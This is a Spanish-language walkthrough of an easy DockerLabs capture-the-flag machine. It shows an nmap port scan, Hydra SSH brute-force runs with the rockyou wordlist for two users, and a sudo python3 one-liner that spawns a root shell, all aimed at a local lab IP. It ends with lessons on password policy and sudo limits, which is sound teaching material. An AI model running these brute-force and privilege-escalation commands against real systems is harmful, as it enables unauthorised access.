# Pequeñas-Mentirosas (DockerLabs) — Writeup

Dificultad: fácil

Esta máquina es un recordatorio de que a veces el camino menos imaginativo, como la fuerza bruta, es el que te abre la puerta cuando todo lo demás falla. Se basa en una serie de descuidos evitables y en no dejar credenciales por defecto o demasiado obvias pululando por el sistema.

IP de laboratorio: `172.17.0.2`

---

## Planteamiento

El ataque sigue una lógica lineal: identificamos al usuario mediante una pista en la web y forzamos el acceso SSH. Una vez dentro, enumeramos el sistema para encontrar a otro usuario, repetimos el proceso de fuerza bruta para escalar de cuenta y finalmente usamos un binario con privilegios sudo para llegar a root.

---

## Paso 0: desplegar el laboratorio

```bash
unzip pequenyas-mentirosas.zip
sudo bash auto_deploy.sh pequenyas-mentirosas.tar
```

---

## Paso 1: escaneo de puertos

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 172.17.0.2
```

El escaneo nos devuelve los puertos 22 (SSH) y 80 (HTTP) abiertos. Es lo estándar en estas máquinas de DockerLabs, así que vamos a echarle un vistazo a la web antes de tocar el SSH.

---

## Paso 2: acceso inicial

Al entrar en la web encuentro un mensaje que apunta directamente al usuario 'a'. Es una pista demasiado clara, así que no pierdo el tiempo buscando vulnerabilidades web complejas. Lanzo Hydra contra el SSH.

```bash
hydra -l a -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2
```

El proceso es rápido y me devuelve la contraseña 'secret'. Entro por SSH y ya estoy dentro del sistema.

---

## Paso 3: escalada de privilegios

Ya dentro, me pongo a mirar qué hay por ahí. Veo que existe un usuario llamado 'spencer'. Si ha colado la fuerza bruta antes, igual vuelve a colar. Pruebo con Hydra de nuevo pero esta vez para el usuario spencer.

```bash
hydra -l spencer -P /usr/share/wordlists/rockyou.txt ssh://172.17.0.2
```

Hydra me saca 'password11'. Cambio de usuario con `su spencer` y miro qué permisos tengo con `sudo -l`. Resulta que puedo ejecutar `/usr/bin/python3` como root sin contraseña. Esto es un regalo de los dioses, porque con un simple comando de GTFOBins pasamos a ser root en un segundo.

```bash
sudo python3 -c 'import os; os.system("/bin/bash")'
```

---

## Conclusión

La lección aquí es sencilla: no reutilices contraseñas flojas y, por favor, limita quién puede ejecutar binarios como python con privilegios sudo. Si dejas que cualquier usuario pueda lanzar un script de sistema, el juego se acaba en cuanto alguien entra en la máquina.

Al final, esta máquina se resuelve con dos ataques de diccionario seguidos. Si tuvieras una política de contraseñas decente o bloqueo de intentos en SSH, el atacante se habría quedado bloqueado en el primer paso. No tiene mucha más ciencia que esa.

---

Basado en el writeup de noneofyour: https://github.com/setyanoegraha/dockerlabs-writeups/blob/main/peque%C3%B1as-mentirosas/Peque%C3%B1as-Mentirosas.md
